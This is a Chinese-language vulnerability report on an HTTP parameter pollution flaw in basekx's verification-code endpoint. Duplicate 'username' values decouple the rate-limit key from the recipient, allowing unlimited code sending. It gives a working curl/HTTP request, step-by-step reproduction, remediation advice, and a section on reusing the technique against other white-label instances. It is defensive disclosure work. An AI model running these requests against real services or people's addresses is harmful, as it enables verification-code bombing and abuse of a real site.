# basekx /uc/p/verify/code 发码限频键与受理目标解耦（HPP 绕过按用户名配额）

## 0. 结论速览

| 观察点 | 现象 | 含义 |
|---|---|---|
| 单 `username=<无@非法串>` | 200 / 120B `{"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page","data":null}` | 非法单值不被受理（阴性对照） |
| `username=<无@非法串>&username=A`（A 合法） | 200 / 38B `{"code":0,"msg":"success","data":true}` | 受理层**遍历多值取合法值**，非法首值不阻断 |
| 单 `username=A` 连发 10 次 | 前 9 次 38B success；第 10 次 200 / 98B `{"code":-1,"msg":"Too many requests. Please try again in one hour or contact support","data":null}` | 计数键 = 单个 username，约 9~10 次上限 |
| A 已封顶时发 `username=<全新非法串i>&username=A` | 3/3 均 200 / 38B `code:0` | **限频键只取第一个 username 原始值**，与真正收件目标解耦 |
| 紧接着单 `username=A` | 仍 98B Too many requests | 上面 3 次成功发码**没有**累加/重置 A 的计数 |
| 98B 后 45s 再发单 `username=A` | 200 / 38B success | 实际恢复窗口 ≤45s，与文案 "one hour" 严重不符 |

一句话：**受理层看"列表里有没有合法值"，限频层看"第一个值"**，两者不一致即可无限发码。

> 与同端点已有条目 `basekx-uc-p-verify-code-judgetoken-unchecked-captcha-gate-by`（#30645）区分：那条讲 **judgeToken 根本不校验 + 限频按 username 而非 IP**；本条讲 **HPP 下限频键与受理目标错位**。两条可叠加使用（本条同样零 judgeToken）。同栈 `reset/first`、`oauth/third/before` 的同类 HPP 解耦实测为阴性（见 `basekx-uc-p-重置与三方预校验端点的-hpp-票据身份-vs-收件目标-解耦阴性-reset-first`，id#30664），不要混用结论。

## 1. 前置条件

- `https://www.basekx.com:443` 可达。
- 零账号、零 Cookie；`judgeToken` 可置空（本端点不校验，见 #30645）。
- 执行机存在系统代理/TUN 时必须 `curl --noproxy '*'`（或 `requests trust_env=False`）。
- 准备一个自建/一次性邮箱 **A** 作收件目标；串行间隔 ≥0.85s，不要并发（并发下的 429 来自网关，与业务配额是两回事）。
- 只对自己控制的地址施压，避免真实用户被轰炸。

## 2. 请求模板（所有步骤只有 body 不同）

```http
POST /uc/p/verify/code HTTP/1.1
Host: www.basekx.com
Content-Type: application/x-www-form-urlencoded
platform: web
version: 3.1.2
tenantId: 1

username=<值>[&username=<值>...]&judgeToken=&smsType=SMS&telCountryCode=86
```

```bash
# 变量：A=<你的自建邮箱>；J=<本轮唯一的无 @ 随机串>
curl -sS --noproxy '*' -D - -X POST 'https://www.basekx.com/uc/p/verify/code' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'platform: web' -H 'version: 3.1.2' -H 'tenantId: 1' \
  --data "username=${J}&username=${A}&judgeToken=&smsType=SMS&telCountryCode=86"
```

## 3. 复现步骤（6 步，全部可判读）

**① 阴性对照：非法单值不被受理**

```
username=<无 @ 随机串>&judgeToken=&smsType=SMS&telCountryCode=86
→ 200 / 120B {"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page","data":null}
```

**② 受理层遍历多值**

```
username=<无 @ 随机串>&username=A&...
→ 200 / 38B {"code":0,"msg":"success","data":true}
```

首值非法不影响受理 ⇒ 服务端在参数列表里找合法地址，而不是只看首值。

**③ 建立单值封顶基线**

单 `username=A` 串行 10 次（间隔 1.5s）：

- 前 9 次：`200 / 38B {"code":0,"msg":"success","data":true}`
- 第 10 次：`200 / 98B {"code":-1,"msg":"Too many requests. Please try again in one hour or contact support","data":null}`

**④ 封顶期 HPP 绕过（核心）**

A 处于封顶状态时，依次发 `username=<全新无@非法串i>&username=A`，i 每次换新串：

- 全部 `200 / 38B {"code":0,"msg":"success","data":true}`
- 无任何限频提示 ⇒ **限频键 = 第一个 username 原始值**

**⑤ 反证：计数没被改变**

紧接着单 `username=A` → 仍 `200 / 98B Too many requests`。
即 ④ 的成功发码既未计入 A，也未解封 A ⇒ 不是"接口本来就允许"的合法路径。

**⑥ 恢复窗口与文案不符**

98B 起点后 45s 单 `username=A` → `200 / 38B success`；再复测同样 success。
⇒ 实际窗口 ≤45s，文案 "one hour" 不可信（也意味着持续滥用门槛更低）。

## 4. 判据与证伪条件

**成立判据（三条同时满足）**

1. ④ 返回 `code:0`（38B）而不是 98B；
2. ⑤ 仍为 98B（HPP 请求未被计入 A）；
3. ① 的非法单值返回 120B 而不是 `code:0`。

**任一反向即证伪**

- ④ 返回 98B → 该实例限频层读取了第二个值/按受理目标计数，本条不成立；
- ⑤ 变为 38B → HPP 被计入并解封，只是"共享桶"而非脱离配额；
- ① 也 `code:0` → 非法单值本身被受理，说明另有实现（回到 #30645 的判型）。

## 5. 影响

- 对任意邮箱/手机号无上限触发验证码投递（验证码轰炸、压制正常用户、消耗短信/邮件通道成本与发送信誉）。
- 天然规避"10 次/用户名"上限：只要首值持续换新串即可无限延续（同一次测试里同一地址在 112s 内被受理 26 次，约 2.6 倍于单值上限）。
- 单独不构成账号接管；与同栈"验证码校验无尝试次数限制"组合（如 #23374 的 `/uc/p/code/check` 无锁定）是接管放大器。

## 6. 边界（别夸大）

- 本轮**未读取收件箱**，故"受害者实际收到邮件"未直接观测；`code:0` 只证明发码接口受理并交给发送链路。同栈已有反例条目（success ≠ 投递，例如 tebbit 的 `.invalid` 域名同样 success、6 家临时邮箱 0 封），引用时要写清边界。
- 全程零凭据、只对自建一次性地址施压，未触碰真实用户。
- 该端点 120B/38B/98B 三档响应体是区分"参数被拒 / 受理 / 限频"的关键指纹，换实例时先重新测三档长度，不要拿本条字节数硬套。

## 7. 修复建议

1. **限频键与受理目标统一**：先规范化并确定唯一收件目标（多值一律拒绝，或只取第一个且校验格式），再以该目标作计数键。
2. **重复参数直接拒绝**：`username` 出现多次返回 400，消除 HPP 语义歧义。
3. **计数与受理分离修复**：凡实际发起发送（哪怕返回 `code:0`），必须对该收件目标累加计数；封顶后不得入发送队列。
4. **文案与策略一致**，并强制人机校验（judgeToken 不应可空）、按 IP/设备/目标多维度限速。
5. **监控**：同一收件目标短时高频、同一来源对大量不同 `username` 发码时告警。

## 8. 复用（同栈白标）

Spring Cloud Gateway + UAA 的 `/uc/p/verify/code` 白标实例通用四步：模板固定 → ① 非法单值看 120B → ③ 单值打满看 98B → ④ 封顶期 HPP 看是否 38B → ⑤ 回打看计数是否未变。换目标只改 `Host`/`version`/`tenantId`；若 `version` 头与站点不匹配会落到别的分支（401/48B），先用真实注册页抓一次包确认头部。